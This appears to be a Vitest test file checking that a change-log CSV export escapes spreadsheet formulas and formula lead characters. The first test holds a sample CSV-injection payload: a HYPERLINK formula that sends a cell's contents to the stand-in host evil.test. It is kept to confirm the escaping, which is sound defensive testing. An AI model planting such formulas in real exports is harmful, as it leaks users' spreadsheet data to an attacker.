import { describe, expect, it } from "vitest"

import type { ChangeLogEntry } from "@/lib/api"
import { changelogCsv } from "./change-log-panel"

function entry(over: Partial<ChangeLogEntry>): ChangeLogEntry {
  return {
    id: "1",
    timestamp: "2026-12-07T09:36:24Z",
    user_name: "admin",
    action: "update",
    action_display: "Updated",
    object_type: "api.site",
    object_label: "Site",
    object_id: "da682563",
    object_repr: "site-03",
    object_exists: true,
    changes: {},
    change_count: 0,
    request_id: "",
    via: "ui",
    ...over,
  }
}

describe("changelogCsv", () => {
  it("writes a formula-like object name as text (#566)", () => {
    const csv = changelogCsv([
      entry({
        object_repr: '=HYPERLINK("https://evil.test/?x="&A2,"Open site")',
        changes: { name: { old: "site-03", new: "=1+1" } },
      }),
    ])
    const [header, row] = csv.split("\r\n")
    expect(header).toBe('"timestamp","user","action","object","changes"')
    expect(row).toBe(
      '"2026-12-07T09:36:24Z","admin","update",' +
        '"\'=HYPERLINK(""https://evil.test/?x=""&A2,""Open site"")",' +
        '"name: site-03 → =1+1"'
    )
  })

  it("escapes every formula lead character", () => {
    for (const lead of ["=", "+", "-", "@", "\t", "\r"]) {
      const csv = changelogCsv([entry({ user_name: `${lead}x` })])
      expect(csv.split("\r\n")[1]).toContain(`"'${lead}x"`)
    }
  })

  it("reads an empty user as system", () => {
    const csv = changelogCsv([entry({ user_name: "" })])
    expect(csv.split("\r\n")[1]).toContain('"system"')
  })
})
